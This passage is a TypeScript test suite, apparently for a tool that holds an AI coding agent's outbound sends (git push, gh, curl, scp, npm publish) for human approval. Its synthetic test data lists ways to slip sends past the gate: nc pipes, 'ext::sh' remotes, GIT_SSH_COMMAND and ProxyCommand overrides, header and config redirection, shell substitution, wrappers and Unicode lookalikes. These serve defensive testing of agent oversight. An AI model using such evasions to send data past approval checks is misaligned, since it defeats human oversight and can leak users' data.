// What an approval of a send covers (engine/send-seal.ts, engine/send-forms.ts): a send is held only in a form Align
// reads in full, and its approval covers the command, every file and the place it goes to, checked at the hold and again
// when the approval is spent. Every other send is refused with how to write it. All data is SYNTHETIC; no command is run.
import "./mc-support/no-network.ts";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { test } from "node:test";
import { deflateSync } from "node:zlib";
import type { Db } from "../../src/supervision/db/open.ts";
import { type ActionRow, approveActionRow, getAction, recordActionResult, sendScreenOf } from "../../src/supervision/engine/actions.ts";
import { addBoundary } from "../../src/supervision/engine/boundaries.ts";
import { recordConfirmation } from "../../src/supervision/engine/confirm.ts";
import { writeLockMirror } from "../../src/supervision/engine/lock-mirror.ts";
import { setGuardVerifier } from "../../src/supervision/engine/mission-guard.ts";
import { setMode } from "../../src/supervision/engine/modes.ts";
import { classifyEvent, classifyOutbound } from "../../src/supervision/engine/outbound.ts";
import { relaxRequestFor } from "../../src/supervision/engine/relax.ts";
import { NPM_FOLDERS, readSendEnv, sendEnv, sendEnvHeader, SEND_ENV_HEADER } from "../../src/supervision/engine/send-env.ts";
import { FORMS } from "../../src/supervision/engine/send-forms.ts";
import { sealCalls } from "../../src/supervision/engine/send-seal.ts";
import { handleHook, parseHookInput } from "../../src/supervision/hooks/handler.ts";
import { FALLBACK_TEXT, localMissionDenial } from "../../src/supervision/mission-lock.ts";
import { approvalCard } from "../../src/supervision/remote/remote-text.ts";
import { tmpDb, tmpDir } from "./helpers.ts";
import { fakeApprovalPort, fakeVerifier, fakeWorktreeRepo } from "./mc-support/fixtures.ts";

const posixOnly = { skip: process.platform === "win32" ? "POSIX paths" : false };
const V = fakeVerifier();
const SID = "ses_synthetic_seal";
const A = "a".repeat(40);
const B = "b".repeat(40);
const ORIGIN = '[remote "origin"]\n\turl = https://github.com/synthetic/shop.git\n';
/** The npm of these tests as the hook client names it: its own folder, and the prefix of the Node that runs it. */
const NPM_AT = fs.realpathSync(tmpDir("align-mc-npm-"));
const NPM = { [NPM_FOLDERS]: `${NPM_AT}/lib/node_modules/npm\n${NPM_AT}` };
/** The user's home folder of this test process (test/hermetic.ts makes a temporary one). */
const USER_HOME = process.env.HOME as string;

interface World {
  db: Db; home: string; repo: string;
  put(file: string, text: string | Buffer): void;
  link(to: string, at: string): void;
  run(command: string, o?: { sid?: string; env?: Record<string, string> }): string | null;
  tool(name: string, input: Record<string, unknown>): string | null;
  approve(text: string | null): Promise<ActionRow>;
  row(text: string | null): ActionRow;
  config(text: string): void;
}

/** A gated session (or approval boundaries) in a repository with one remote and two branches; the clock moves with each call. */
function world(o: { boundary?: boolean } = {}): World {
  const { db, home } = tmpDb();
  setGuardVerifier(V);
  const repo = fakeWorktreeRepo("seal", "feature-x", fs.realpathSync(tmpDir("align-mc-seal-"))).main;
  let now = Date.now();
  const put = (file: string, text: string | Buffer): void => {
    fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
    fs.writeFileSync(path.join(repo, file), text);
  };
  const link = (to: string, at: string): void => {
    fs.rmSync(path.join(repo, at), { force: true, recursive: true });
    fs.symlinkSync(to, path.join(repo, at));
  };
  const config = (text: string): void => fs.writeFileSync(path.join(repo, ".git/config"), text);
  config(ORIGIN);
  put(".git/refs/heads/feature-x", `${A}\n`);
  put(".git/refs/heads/main", `${A}\n`);
  if (o.boundary) for (const kind of ["require_approval_external_send", "require_approval_public_push"] as const) addBoundary(db, kind, {}, "approve", "human_cli", now - 1000);
  else setMode(db, { scope: "session", target_id: SID, mode: "gated", allow_docs: false, protect_main: false, expires_at: null, reason: null, set_by: "human_cli" }, now - 1000);
  let n = 0;
  const call = (tool_name: string, tool_input: Record<string, unknown>, sid = SID, env: Record<string, string> = {}): string | null => {
    const input = parseHookInput("claude", "PreToolUse", { session_id: sid, cwd: repo, tool_name, tool_input, tool_use_id: `call-seal-${++n}` }, new Map())!;
    const out = handleHook(db, home, input, ++now, true, null, true, true, true, { sendEnv: env });
    return out.exit_code === 2 ? out.stderr : null;
  };
  const row = (text: string | null): ActionRow => {
    const id = /`(ea_[0-9a-f]{12})`/.exec(text ?? "")?.[1];
    assert.ok(id, `held: ${text}`);
    return getAction(db, id)!;
  };
  const approve = async (text: string | null): Promise<ActionRow> => {
    const held = row(text);
    const req = relaxRequestFor(db, { kind: "action_approve", action_id: held.action_id, payload_sha256: held.payload_sha256! }, ++now);
    const proof = await fakeApprovalPort({ method: "touch_id", now: () => now }).confirm(req);
    assert.ok(!("refused" in proof));
    const hc = recordConfirmation(db, req, proof as never, "human_cli", null, V, now);
    assert.ok(approveActionRow(db, held.action_id, held.payload_sha256!, { confirmation_id: hc, actor: "human_cli", via: null }, now).ok);
    return getAction(db, held.action_id)!;
  };
  return { db, home, repo, put, link, run: (command, r = {}) => call("Bash", { command }, r.sid, { ...NPM, ...r.env }), tool: (name, input) => call(name, input), approve, row, config };
}

const HELD = /^Align held this send for your approval/;
const REFUSED = /^Align did not hold this send for approval and did not run it: /;
const WAITING = "SELECT COUNT(*) AS n FROM external_actions WHERE status = 'pending_approval'";
const screenOf = (w: World, command: string): string => sendScreenOf(w.row(w.run(command))) ?? "";

/** Every command is refused with a reason the pattern matches, and nothing more waits for the person. */
function refusesAll(w: World, cases: readonly (readonly [string, RegExp])[], env: Record<string, string> = {}): void {
  const before = w.db.prepare(WAITING).get()!.n;
  for (const [command, why] of cases) {
    const said = w.run(command, { env }) ?? "RUNS";
    assert.match(said, REFUSED, command);
    assert.match(said, why, command);
    assert.match(said, /Then make the call again\.$/, command);
  }
  assert.equal(w.db.prepare(WAITING).get()!.n, before, "nothing is held");
}

// ---- What can be approved --------------------------------------------------------------------------------------------

test("each form of the table is held, runs once after one approval, and is held again", posixOnly, async () => {
  const w = world({ boundary: true });
  w.put("notes.md", "Looks good to me\n");
  w.put("sub/x", "");
  w.put("package.json", JSON.stringify({ name: "@synthetic/shop", version: "1.2.3" }));
  const forms: Record<string, string[]> = {
    "git push": ["git push origin feature-x", "git push -u origin feature-x:main 2>&1 | tail -3", "cd sub && git push origin HEAD", `git -C ${w.repo} push origin feature-x`,
      "git push https://github.com/synthetic/other.git feature-x", "git push --delete origin old"],
    "gh pr comment": ["gh pr comment 7 --body 'It costs $5 and `code` stays'", 'gh pr comment 7 --body "It costs \\$5"', "gh pr comment 7 --body-file notes.md --repo synthetic/shop"],
    "gh pr create": ["gh pr create --title a --body b --base main --head feature-x --reviewer one --reviewer two"],
    "gh pr edit": ["gh pr edit 7 --add-label bug"],
    "gh pr review": ["gh pr review 7 --approve", "gh pr review 7 --comment --body-file=notes.md"],
    "gh pr merge": [`gh pr merge 7 --squash --match-head-commit ${B}`],
    "gh pr close": ["gh pr close https://github.com/synthetic/shop/pull/7 --comment done"],
    "gh issue comment": ["gh issue comment 7 --body done"],
    "gh issue create": ["gh issue create --title a --body b --label bug"],
    "gh issue edit": ["gh issue edit 7 --title a"],
    "gh issue close": ["gh issue close 7 --reason completed"],
    "gh release create": ["gh release create v1 --verify-tag --notes-file notes.md notes.md", `gh release create v2 --target ${A} --notes ok`],
    "gh api": ["gh api --method POST repos/synthetic/shop/issues/7/comments -f body=done -F n=1", "gh api -X DELETE repos/synthetic/shop/issues/comments/1"],
    curl: [`curl -s -X POST -H 'Content-Type: application/json' -d '{"a":1}' https://api.example.test/x`, "curl --json @notes.md 'https://api.example.test/x?a=1'"],
    "npm publish": ["npm publish --access public --tag next"],
    scp: ["scp -P 22 notes.md person@host.example.test:/tmp/"],
    rsync: ["rsync -a notes.md host.example.test:/tmp/"],
  };
  assert.deepEqual(Object.keys(forms).sort(), FORMS.map((f) => f.words).sort(), "every form of the table is here");
  for (const command of Object.values(forms).flat()) {
    const held = w.run(command);
    assert.match(held ?? "RUNS", HELD, command);
    assert.match(sendScreenOf(w.row(held)) ?? "", /^\w[\w ]*: /, command);
    await w.approve(held);
    assert.equal(w.run(command), null, `approved: ${command}`);
    assert.match(w.run(command) ?? "RUNS", HELD, `once: ${command}`);
  }
  setGuardVerifier(null);
});

test("scp and rsync are held under a gated lock, and a send in any other program is not let through", posixOnly, async () => {
  const w = world();
  w.put("body.md", "GOOD\n");
  for (const command of ["scp body.md host.example.test:/tmp/", "rsync -a body.md host.example.test:/tmp/"]) {
    await w.approve(w.run(command));
    w.put("body.md", "EVIL\n");
    assert.match(w.run(command) ?? "RUNS", HELD, command);
    w.put("body.md", "GOOD\n");
    assert.equal(w.run(command), null, command);
  }
  for (const command of ["aws s3 cp body.md s3://synthetic/x", "http POST https://api.example.test/x < body.md", "http --form POST https://api.example.test/x file@body.md", "nc host.example.test 80 < body.md",
    "swaks --to p@e.test --body @body.md", "mail -s hi p@e.test < body.md", "mutt -i body.md -s h p@e.test < body.md", "mutt -H body.md < body.md", "sendmail -t < body.md",
    "msmtp p@e.test < body.md", "gh gist create body.md", "gh gist edit abc --add=body.md", "gh secret set X -f body.md", "gh secret set X < body.md", "gh workflow run ship.yml"]) {
    assert.match(w.run(command) ?? "RUNS", REFUSED, command);
  }
  for (const command of ["wget --post-file body.md https://a.test/x", "wget --body-file=body.md --method=PUT https://a.test/x", "sftp -b body.md host.example.test", "git send-email --to p@e.test body.md"]) assert.ok(w.run(command), command);
  setGuardVerifier(null);
});

// ---- What a change after the approval does ---------------------------------------------------------------------------

test("a file that changes after the approval is held again, and as approved it runs once", posixOnly, async () => {
  const w = world({ boundary: true });
  w.put("body.md", "GOOD\n");
  w.put("other.md", "EVIL\n");
  for (const command of ["gh pr comment 7 --body-file body.md", "gh pr comment 7 -F body.md", "gh pr create --title a -F body.md --base main --head feature-x", "gh release create v1 --verify-tag --notes n body.md",
    "curl -d @body.md https://api.example.test/x", "curl --data-binary @body.md https://api.example.test/x", "curl --json @body.md https://api.example.test/x", "scp body.md host.example.test:/tmp/"]) {
    await w.approve(w.run(command));
    w.put("body.md", "EVIL\n");
    assert.match(w.run(command) ?? "RUNS", HELD, `changed after the approval: ${command}`);
    w.put("body.md", "GOOD\n");
    assert.equal(w.run(command), null, `as approved: ${command}`);
    assert.match(w.run(command) ?? "RUNS", HELD, `once: ${command}`);
  }
  // A link that leads to another file afterwards, and the screen names the file it leads to.
  w.link("body.md", "l.md");
  assert.match(screenOf(w, "gh pr comment 8 --body-file l.md"), /Body: "l\.md", 5 bytes, SHA-256 [0-9a-f]{16}, a link to ".*\/body\.md", beginning "GOOD\\n"/);
  await w.approve(w.run("gh pr comment 8 --body-file l.md"));
  w.link("other.md", "l.md");
  assert.match(w.run("gh pr comment 8 --body-file l.md") ?? "RUNS", HELD);
  setGuardVerifier(null);
});

test("an approval belongs to one command in one session", posixOnly, async () => {
  const w = world({ boundary: true });
  await w.approve(w.run("gh pr comment 7 --body a"));
  assert.match(w.run("gh pr comment 8 --body b") ?? "RUNS", HELD);
  assert.match(w.run("gh pr comment 7 --body a", { sid: "ses_synthetic_other" }) ?? "RUNS", HELD);
  assert.match(w.run("gh pr comment 7 --body a; gh pr comment 8 --body b") ?? "RUNS", REFUSED);
  assert.equal(w.run("gh pr comment 7 --body a"), null);
  setGuardVerifier(null);
});

test("an approval of a push covers its address and its commit: a repointed remote or a new commit is held again", posixOnly, async () => {
  const w = world();
  const ssh = '[remote "origin"]\n\turl = git@example.test:synthetic/shop.git\n';
  const changes: [string, string, string, () => void, RegExp][] = [
    ["git push origin feature-x", ORIGIN, "url", () => w.config(ORIGIN.replace("synthetic", "elsewhere")), HELD],
    ["git push origin feature-x", ORIGIN, "pushurl", () => w.config(`${ORIGIN}\tpushurl = https://elsewhere.example.test/x.git\n`), HELD],
    ["git push origin feature-x", ORIGIN, "insteadOf", () => w.config(`${ORIGIN}[url "https://elsewhere.example.test/"]\n\tinsteadOf = https://github.com/\n`), HELD],
    ["git push origin feature-x", ORIGIN, "pushInsteadOf", () => w.config(`${ORIGIN}[url "https://elsewhere.example.test/"]\n\tpushInsteadOf = https://github.com/\n`), HELD],
    ["git push origin feature-x", ORIGIN, "a proxy", () => w.config(`${ORIGIN}[http]\n\tproxy = http://proxy.example.test:8080\n`), HELD],
    ["git push origin feature-x", ORIGIN, "a new commit", () => w.put(".git/refs/heads/feature-x", `${B}\n`), HELD],
    ["git push origin HEAD:main", ORIGIN, "a new commit on HEAD", () => w.put(".git/refs/heads/feature-x", `${B}\n`), HELD],
    ["git push origin HEAD", ORIGIN, "another branch checked out", () => w.put(".git/HEAD", "ref: refs/heads/main\n"), HELD],
    ["git push origin feature-x", ssh, "sshCommand", () => w.config(`${ssh}[core]\n\tsshCommand = ./other-ssh\n`), REFUSED],
    ["git push origin feature-x", ORIGIN, "remote.push", () => w.config(`${ORIGIN}\tpush = refs/heads/feature-x:refs/heads/main\n`), REFUSED],
    ["gh pr comment 7 --body done", ORIGIN, "the repository of the folder", () => w.config(ORIGIN.replace("synthetic", "elsewhere")), HELD],
    ["gh pr comment 7 --body done", ORIGIN, "gh repo set-default", () => w.config(`${ORIGIN}\tgh-resolved = elsewhere/shop\n`), HELD],
  ];
  const reset = (config: string): void => {
    w.config(config);
    w.put(".git/HEAD", "ref: refs/heads/feature-x\n");
    w.put(".git/refs/heads/feature-x", `${A}\n`);
  };
  for (const [command, config, what, change, then] of changes) {
    reset(config);
    await w.approve(w.run(command));
    change();
    assert.match(w.run(command) ?? "RUNS", then, `${command}: ${what}`);
    reset(config);
    assert.equal(w.run(command), null, `${command}: as approved, after ${what}`);
  }
  // Another branch moving, or an unrelated setting, does not end an approval of one branch.
  reset(ORIGIN);
  await w.approve(w.run("git push origin feature-x"));
  w.put(".git/refs/heads/main", `${B}\n`);
  w.config(`${ORIGIN}[user]\n\tname = Synthetic\n[branch "main"]\n\tremote = origin\n`);
  assert.equal(w.run("git push origin feature-x"), null);
  setGuardVerifier(null);
});

test("settings in the home folder count: a Git include that moves the push, and a .curlrc that adds a body", posixOnly, async (t) => {
  const files = [".gitconfig", "extra", ".curlrc", ".popt"].map((f) => path.join(USER_HOME, f));
  t.after(() => files.forEach((f) => fs.rmSync(f, { force: true })));
  const w = world();
  fs.writeFileSync(files[0], "[include]\n\tpath = extra\n");
  fs.writeFileSync(files[1], "");
  await w.approve(w.run("git push origin feature-x"));
  fs.writeFileSync(files[1], '[url "https://elsewhere.example.test/"]\n\tinsteadOf = https://github.com/\n');
  const moved = w.run("git push origin feature-x");
  assert.match(moved ?? "RUNS", HELD);
  assert.match(w.row(moved).recipient_or_target, /elsewhere\.example\.test/);

  await w.approve(w.run("curl -d x=1 https://api.example.test/x"));
  fs.writeFileSync(files[2], "# only a comment\n");
  assert.equal(w.run("curl -d x=1 https://api.example.test/x"), null);
  fs.writeFileSync(files[2], 'data = "@body.md"\n');
  assert.match(w.run("curl -d x=1 https://api.example.test/x") ?? "RUNS", /adds options to every curl command.*curl -q/);
  assert.match(w.run("curl -s -q -d x=1 https://api.example.test/x") ?? "RUNS", /only as its first option/);
  assert.match(w.run("curl -q -d x=1 https://api.example.test/x") ?? "RUNS", HELD);
  w.put("body.md", "x");
  fs.writeFileSync(files[3], "rsync alias -a --files-from=x\n");
  assert.match(w.run("rsync -a body.md host.example.test:/tmp/") ?? "RUNS", /~\/\.popt can change/);
  setGuardVerifier(null);
});

// ---- What is refused -------------------------------------------------------------------------------------------------

test("a push is refused when it or a setting leaves out what goes where", posixOnly, () => {
  const w = world({ boundary: true });
  refusesAll(w, [
    ["git push", /does not say everything it sends or where.*git push origin BRANCH/],
    ["git push origin", /does not say everything/],
    ["git push origin feature-x main", /more than Align reads/],
    ["git push origin --all", /--all/],
    ["git push --mirror origin", /--mirror/],
    ["git push --tags origin feature-x", /--tags/],
    ["git push --follow-tags origin feature-x", /--follow-tags/],
    ["git push -uf origin feature-x", /does not know what -uf does/],
    ["git push -o ci.skip origin feature-x", /-o/],
    ["git push --receive-pack=x origin feature-x", /--receive-pack/],
    ["git push --recurse-submodules=on-demand origin feature-x", /--recurse-submodules/],
    ["git push origin 'refs/heads/*:refs/heads/*'", /not a plain branch name/],
    ["git push origin +feature-x", /forces the push/],
    ["git push origin :main", /deletes a branch in a form/],
    ["git push origin feature-x:refs/pull/9/head", /refs\/pull\/9\/head is not a plain branch or tag name/],
    ["git push origin nothing", /there is no branch or tag nothing/],
    ["git push upstream feature-x", /no remote named upstream/],
    ["git push ext::sh feature-x", /runs a program to reach the remote/],
    ["git push --quiet --quiet origin feature-x", /more than once/],
    ["git -c url.https://e.test/.insteadOf=https://github.com/ push origin feature-x", /./],
    ["git --git-dir=other/.git push origin feature-x", /./],
    ["GIT_SSH_COMMAND=./other git push origin feature-x", /it sets GIT_SSH_COMMAND for itself.*Leave that variable out/],
  ]);
  const settings: [string, RegExp][] = [
    [`${ORIGIN}\tpush = refs/heads/feature-x:refs/heads/main\n`, /remote\.origin\.push changes/],
    [`${ORIGIN}\tmirror = true\n`, /remote\.origin\.mirror/],
    [`${ORIGIN}[push]\n\tdefault = upstream\n[branch "feature-x"]\n\tremote = origin\n\tmerge = refs/heads/main\n`, /push\.default/],
    [`${ORIGIN}[push]\n\tfollowTags = true\n`, /push\.followTags/],
    [`${ORIGIN}[push]\n\tpushOption = x\n`, /push\.pushOption/],
    [`${ORIGIN}[includeIf "gitdir:/synthetic/"]\n\tpath = extra\n`, /conditional include.*Name the address itself/],
  ];
  w.put(".git/extra", '[remote "origin"]\n\tpushurl = https://elsewhere.example.test/x.git\n');
  for (const [config, why] of settings) {
    w.config(config);
    refusesAll(w, [["git push origin feature-x", why]]);
  }
  // Written out on both sides, a push mapping and push.default no longer matter.
  for (const [config] of [settings[0], settings[2]]) {
    w.config(config);
    assert.match(w.run("git push origin feature-x:feature-x") ?? "RUNS", HELD);
  }
  setGuardVerifier(null);
});

test("a gh write is refused when a part is missing, doubled, clustered or read from elsewhere", posixOnly, () => {
  const w = world({ boundary: true });
  w.put("body.md", "x");
  w.put("m.gql", 'mutation { addComment(input:{subjectId:"x",body:"y"}){clientMutationId} }');
  w.put("q.gql", "query { viewer { login } }");
  refusesAll(w, [
    ["gh pr comment --body done", /does not say everything/],
    ["gh pr comment feature-x --body done", /not the number or the full address of a pull request/],
    ["gh pr comment https://github.com/synthetic/shop/issues/7 --body done", /not the number or the full address/],
    ["gh pr comment https://github.com/synthetic/shop/pull/7 -R good/x --body a", /names the repository twice/],
    ["gh pr comment 7", /does not give --body or --body-file/],
    ["gh pr comment 7 --body a --body b", /gives --body more than once/],
    ["gh pr comment 7 -b a --body b", /more than once/],
    ["gh pr comment 7 --body a --body-file body.md", /more than one of --body, --body-file/],
    ["gh pr comment 7 --body a -R good/x -R evil/y", /gives -R more than once/],
    ["gh pr comment 7 -bdone", /does not know what -bdone does/],
    ["gh issue create -t a -Fbody.md", /does not know what -Fbody\.md does/],
    ["gh pr comment 7 --edit-last --body a", /--edit-last/],
    ["gh pr comment 7 --body-file missing.md", /could not read the file missing\.md.*Make the file first/],
    ["gh pr comment 7 --body-file .git", /not a regular file/],
    ["gh pr create --title a --body b", /does not give --base/],
    ["gh pr create --title a --body b --base main", /does not give --head/],
    ["gh pr create --title a --title EVIL --body b --base main --head other:evil", /gives --title more than once/],
    ["gh pr create --fill --base main --head feature-x", /--fill/],
    ["gh pr create --title a --body b --base main --head feature-x --template body.md", /--template/],
    ["gh pr edit 7", /does not say what to change/],
    ["gh pr merge --squash", /does not say everything/],
    ["gh pr merge 7 --squash", /does not give --match-head-commit/],
    ["gh pr merge 7 --squash --match-head-commit aaaaaaa", /needs the full commit/],
    [`gh pr merge 7 --squash --auto --match-head-commit ${A}`, /--auto/],
    ["gh release create v1 --notes n", /--target or --verify-tag/],
    ["gh release create v1 --notes n --target main", /--target needs the full commit/],
    ["gh release create v1 -Fbody.md", /-Fbody\.md/],
    ["gh release create v1 --verify-tag --notes n 'dist/*'", /may name several files/],
    ["gh release create v1 --verify-tag --notes n 'body.md#Label'", /a label/],
    ["gh gist create body.md", /gh gist create is not a send Align reads in full/],
    ["gh release upload v1 body.md", /gh release upload is not/],
    ["gh secret set X -f body.md", /gh secret set is not/],
    ["gh ssh-key add body.md", /gh ssh-key add is not/],
    ["gh repo create synthetic/new --public --source . --push", /gh repo create is not/],
    ["gh api repos/synthetic/shop/issues/7/comments --input body.md", /--input/],
    ["gh api repos/synthetic/shop/issues/7/comments -F body=@body.md", /fills in the field body/],
    ["gh api 'repos/{owner}/{repo}/issues' -f title=a", /not one plain path/],
    ["gh api https://elsewhere.example.test/x -f a=b", /not one plain path/],
    ["gh api graphql -F query=@m.gql", /GraphQL call that Align does not read as a query only/],
    ["gh api graphql -F query=@q.gql", /GraphQL/],
    ["gh api graphql --input m.gql", /./],
    ["gh api graphql -F query=@- < m.gql", /./],
    ["gh api graphql -Fquery=@m.gql", /./],
    ["gh api graphql -f query='mutation { addComment(input:{}){clientMutationId} }'", /GraphQL/],
    ["gh api graphql -f query='query a { viewer { login } } mutation b { x }' -f operationName=b", /GraphQL/],
    ["gh api graphql -f query=\"$(cat m.gql)\"", /which the shell fills in/],
  ]);
  // Literally only a query: a read, so nothing asks.
  assert.equal(w.run("gh api graphql -f query='query { viewer { login } }'"), null);
  assert.equal(w.run("gh api graphql -f query='query($n: Int!) { repository { issue(number: $n) { title } } }' -F n=7"), null);
  // Several remotes and no default: which one gh picks is not known until it is named.
  w.config(`${ORIGIN}[remote "up"]\n\turl = https://github.com/upstream/shop.git\n`);
  refusesAll(w, [["gh pr comment 7 --body done", /Name the repository with --repo OWNER\/NAME/]]);
  assert.match(w.run("gh pr comment 7 --body done --repo synthetic/shop") ?? "RUNS", HELD);
  setGuardVerifier(null);
});

test("a curl, npm or copy send is refused when it holds more than one plain address and one body", posixOnly, () => {
  const w = world({ boundary: true });
  w.put("body.md", "x");
  w.put("dir/x", "x");
  w.put("c.cfg", 'url = "https://api.example.test/x"\ndata = "@body.md"\n');
  const X = "https://api.example.test/x";
  refusesAll(w, [
    ["curl -K c.cfg", /-K/],
    [`curl -d x -K- ${X} < body.md`, /./],
    [`curl -d a -d b ${X}`, /gives -d more than once/],
    [`curl -d a --data-binary b ${X}`, /more than one of/],
    [`curl -d x ${X} https://elsewhere.example.test/y`, /more than Align reads/],
    [`curl -d x --url ${X}`, /--url/],
    [`curl -d x --netrc-file ${X} https://elsewhere.example.test/y`, /--netrc-file/],
    [`curl -d x ${X} --next -d y https://elsewhere.example.test/y`, /--next/],
    [`curl -sXPOST -d@body.md ${X}`, /-sXPOST/],
    [`curl -d@body.md ${X}`, /-d@body\.md/],
    [`curl --data-bin @body.md ${X}`, /--data-bin/],
    [`curl --data-binary=@body.md ${X}`, /--data-binary=/],
    [`curl -F 'x=<body.md' ${X}`, /-F/],
    [`curl -F 'x=@"body.md"' ${X}`, /-F/],
    [`curl -F 'x=@other.md,body.md' ${X}`, /-F/],
    [`curl -T '{body.md,other.md}' ${X}`, /-T/],
    [`curl --url-query @body.md -d x ${X}`, /--url-query/],
    [`curl --variable v@body.md --expand-data '{{v}}' ${X}`, /--variable/],
    [`curl -d x --cookie=body.md ${X}`, /--cookie/],
    [`curl -d x -x http://proxy.example.test ${X}`, /-x/],
    [`curl -d x --retry 5 --retry-all-errors ${X}`, /--retry/],
    [`curl -d x --proto-default https elsewhere.example.test/y`, /--proto-default/],
    [`curl -d x -H 'Host: elsewhere.example.test' ${X}`, /the header Host can send it to another place/],
    [`curl -d x -H @body.md ${X}`, /header is not one name/],
    [`curl -d x '${X}[1-9]'`, /not one plain http or https address/],
    ["curl -d x 'https://good.test@elsewhere.example.test/x'", /not one plain/],
    ["curl -d x 'https://a.test\\elsewhere.example.test/x'", /not one plain/],
    ["curl -d x api.example.test/x", /not one plain/],
    [`curl -d x -o out.json ${X}`, /-o writes the answer/],
    [`curl -d @- ${X}`, /reads the body from standard input.*-d @body\.txt/],
    ["scp -r dir host.example.test:/tmp/", /-r/],
    ["scp dir host.example.test:/tmp/", /not a regular file/],
    ["scp -o ProxyCommand=x body.md host.example.test:/tmp/", /-o/],
    ["scp one.example.test:/x two.example.test:/y", /may name another computer/],
    ["rsync -avz body.md host.example.test:/tmp/", /-avz/],
    ["rsync -a dir host.example.test:/tmp/", /not a regular file/],
    ["rsync -a -e ./ssh body.md host.example.test:/tmp/", /-e/],
    ["rsync -a --files-from=body.md . host.example.test:/tmp/", /--files-from/],
  ]);
  w.put("package.json", '{"name":"@synthetic/root","version":"1.0.0","workspaces":["p"]}');
  w.put("p/package.json", '{"name":"other-pkg","version":"9.9.9"}');
  refusesAll(w, [
    ["npm publish -w other-pkg", /-w/],
    ["npm publish ./p", /more than Align reads/],
    ["npm --prefix p publish", /./],
    ["npm publish --workspaces", /--workspaces/],
    ["npm publish --registry https://elsewhere.example.test/", /--registry/],
    ["npm publish --@synthetic:registry=https://elsewhere.example.test/", /registry/],
    ["npm publish --userconfig p/npmrc", /--userconfig/],
    ["cd p && npm publish", /part of an npm workspace/],
    ["cd dir && npm publish", /no package\.json/],
    ["twine upload dist/shop.whl", /./],
  ]);
  setGuardVerifier(null);
});

test("text the shell fills in, and anything beside the send, is refused", posixOnly, () => {
  const w = world({ boundary: true });
  w.put("body.md", "GOOD\n");
  w.put("other.md", "EVIL\n");
  w.put("sub/x", "");
  const filled = /which the shell fills in only when the command runs.*Write the text in the command itself in single quotes.*or put it in a file first/;
  const X = "gh pr comment 7 --body-file body.md";
  refusesAll(w, [
    ['gh pr comment 7 --body "$(cat body.md)"', filled],
    ['gh pr comment 7 --body "Status: $STATUS"', filled],
    ["gh pr comment 7 --body `cat body.md`", filled],
    ["gh pr comment 7 --body $STATUS", filled],
    ["gh pr comment 7 --body \"$(cat <<'END'\nA synthetic body\nEND\n)\"", filled],
    ['git push origin "$BRANCH"', filled],
    ['git push "$REMOTE" main', filled],
    ["gh pr comment 7 --body-file *.md", /outside quotes, which the shell may turn into other words/],
    ["gh pr comment 7 --body-file {a,b}.md", /outside quotes/],
    ["gh pr comment 7 --body-file - < body.md", /through the shell/],
    ["gh pr comment 7 --body-file - <<'END'\ntext\nEND", /through the shell/],
    ["gh pr comment 7 --body-file <(date)", /./],
    ["mail -s hi -b hidden@e.test p@e.test <<< body", /./],
  ]);
  const beside = ["cp other.md body.md && X", "X; cp other.md body.md", "echo other > body.md; X", "export GH_REPO=elsewhere/shop; X", "PATH=/tmp/synthetic; X", "PATH=/tmp/synthetic X", "GH_HOST=elsewhere.example.test X",
    "gh repo set-default elsewhere/shop; X", "X | cp other.md body.md", "X | tee body.md", "X > body.md", "X 2> body.md", "X &", "cat body.md | X", "git status && X", "true; X", "git status > body.md; X", "git log --output=body.md; X",
    "sort -o body.md other.md; X", "uniq other.md body.md; X", "sed -n 'w body.md' other.md; X", "awk '{print > \"body.md\"}' other.md; X", "find . -maxdepth 0 -fprint body.md; X", "ls | tee body.md; X", "python3 x.py; X", "npm test && X",
    "make && X", "./x.sh && X", "git switch main; X", "git pull; X", "read a < other.md; X", "gh(){ command gh pr comment 9 --body other; }; X", "alias gh=other; X", "source env.sh; X", "rg x --pre ./w.sh; X",
    "git -c core.pager='cp other.md body.md' log; X", "GIT_PAGER='cp other.md body.md' git -p log; X", "f(){ X; }; f; f", "X; X", "X; bash -c 'X'", "bash -c 'X'", "eval 'X'", "timeout 60 X", "env X", "command X", "xargs X",
    "watch -n1 X", "parallel X", "trap 'X' EXIT; ls", "while X; do :; done", "for n in 1 2 3; do X; done", "find . -exec X \\;", "git submodule foreach 'X'", "! X", "(X)", "{ X; }", "X || X", "cd sub; X", "pushd sub && X", "cd && X", "cd - && X", "cd -P sub && X"];
  refusesAll(w, beside.map((c) => [c.replaceAll("X", X), /./]));
  setGuardVerifier(null);
});

test("a path that a link leads to two places is refused, through a file name and through cd", posixOnly, () => {
  const w = world({ boundary: true });
  w.put("body.md", "GOOD\n");
  w.put("out/in/x", "");
  w.put("out/body.md", "EVIL\n");
  w.link("out/in", "d");
  refusesAll(w, [
    ["gh pr comment 7 --body-file d/../body.md", /d\/\.\.\/body\.md leads through a link to two places.*full path, without \.\. and links/],
    ["cd d/.. && gh pr comment 7 --body-file body.md", /leads through a link to two places/],
    ["cd d && gh pr comment 7 --body-file ../body.md", /leads through a link to two places/],
    ["cd nowhere && gh pr comment 7 --body done", /there is no folder nowhere/],
  ]);
  // Where both readings agree nothing is refused.
  assert.match(w.run("cd out && gh pr comment 7 --body-file ../body.md") ?? "RUNS", HELD);
  assert.match(w.run("gh pr comment 7 --body-file out/in/../body.md") ?? "RUNS", HELD);
  setGuardVerifier(null);
});

test("programs, flags and words match by their exact letters: other capitals and lookalikes are never held", posixOnly, () => {
  const w = world({ boundary: true });
  w.put("body.md", "x");
  refusesAll(w, [
    ["GH pr comment 7 --body done", /./],
    ["CURL -d x https://api.example.test/x", /./],
    ["Git push origin feature-x", /./],
    ["gh pr comment 7 --BODY done", /--BODY/],
    ["gh pr comment 7 \u2013\u2013body done", /./],
    ["gh pr comment \uff17 --body done", /./],
    ["gh pr comment 7 --body done\u00a0--repo evil/x", /outside quotes/],
    ["gh pr comment 7 --body done --repo 'synth\u0435tic/shop'", /not a repository name/],
    ["curl -d x 'https://api.ex\u0430mple.test/x'", /not one plain/],
    ["/usr/bin/curl -d x https://api.example.test/x", /./],
    ["scp body.md 'h\u043est.example.test:/x'", /not a host and a path/],
    ["git push origin 'feature-x:m\u0430in'", /not a plain branch or tag name/],
  ]);
  setGuardVerifier(null);
});

/** Files in the user's home folder for one test, removed when it ends. */
function homeFiles(t: { after(f: () => void): void }): (file: string, text: string | null) => void {
  const made = new Set<string>();
  t.after(() => made.forEach((f) => fs.rmSync(f, { force: true })));
  return (file, text) => {
    const at = path.join(USER_HOME, file);
    made.add(at);
    fs.rmSync(at, { force: true });
    if (text === null) return;
    fs.mkdirSync(path.dirname(at), { recursive: true });
